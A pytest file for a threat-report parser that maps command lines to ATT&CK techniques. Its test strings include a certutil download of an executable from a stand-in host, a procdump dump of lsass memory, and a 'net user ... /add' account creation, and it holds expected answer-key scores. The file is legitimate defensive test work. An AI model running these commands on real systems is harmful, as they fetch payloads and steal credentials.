"""Tests for reports/report_parser.py and tools/eval_extraction.py (FYP-II, TC-101)."""
import os
import sys

REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, REPO)
sys.path.insert(0, os.path.join(REPO, "tools"))

from reports.report_parser import html_to_text, to_text, passages, extract_all  # noqa: E402
import eval_extraction  # noqa: E402


def techs(found):
    return {f["technique"]: f["command"] for f in found}


def test_html_to_text_drops_script_and_keeps_code_lines():
    html = "<html><head><script>alert(1)</script></head><body><p>Seen:</p><pre><code>whoami /priv</code></pre></body></html>"
    text = html_to_text(html)
    assert "alert" not in text
    assert "whoami /priv" in text.splitlines()


def test_refang():
    assert "http://10.0.0.5/a" in to_text("hxxp://10.0.0[.]5/a")


def test_passages_split_sentences():
    assert passages("One thing. Two things.\nThree") == ["One thing.", "Two things.", "Three"]


def test_several_techniques_in_one_sentence():
    found = techs(extract_all("They ran whoami /priv and then certutil.exe -urlcache -f http://x/a.exe a.exe."))
    assert set(found) == {"T1033", "T1105"}
    assert found["T1105"].startswith("certutil.exe -urlcache")


def test_same_program_resolved_by_sub_command():
    found = techs(extract_all("net use \\\\srv\\C$ /user:a b\nnet user bob Pa55! /add\nnet stop Spooler /y"))
    assert found["T1021.002"].startswith("net use")
    assert found["T1136.001"].startswith("net user") and found["T1136.001"].endswith("/add")
    assert found["T1489"].startswith("net stop")


def test_64_bit_name_and_wrapped_line():
    found = techs(extract_all("The dump was made with procdump64.exe -ma lsass.exe\nC:\\t\\l.dmp by the actor."))
    assert "lsass" in found["T1003.001"]


def test_quoted_program_path_keeps_arguments():
    found = techs(extract_all('ran "C:\\Program Files\\Wireshark\\tshark.exe" -i 1 -w C:\\a.pcap'))
    assert found["T1040"].endswith("-w C:\\a.pcap")


def test_attack_id_without_command():
    found = extract_all("The group uses BITS Jobs (T1197).")
    assert found == [{"technique": "T1197", "command": "", "evidence": found[0]["evidence"], "method": "attack_id"}]


def test_no_technique():
    assert extract_all("Patch your VPN appliances and rotate certificates.") == []


def test_development_key_scores(tmp_path):
    m, rows = eval_extraction.main(["--out", str(tmp_path)])
    assert m["expected"] == 18 and m["found"] == 18 and m["false_positives"] == 0
    assert m["command_hits"] == m["command_expected"] == 17
    assert (tmp_path / "extraction_eval.md").exists()


def test_holdout_key_runs_and_known_false_positives(tmp_path):
    key = os.path.join(REPO, "data", "report_answer_key_holdout")
    m, rows = eval_extraction.main(["--key", key, "--out", str(tmp_path)])
    assert m["expected"] == 8 and m["found"] == 8
    # Known limit: harmless tool use named in a report is still reported (program name matching has no context).
    fps = {(r["report"], r["technique"]) for r in rows if r["expected"] == "no"}
    # 2026-12-12: T1105 for "certutil -hashfile" is no longer reported. The T1105 argument rule (a URL,
    # share path, -urlcache or -verifyctl) was added for real CAPE reports, not tuned on this key.
    assert fps == {("h02_benign_mentions.txt", "T1615")}
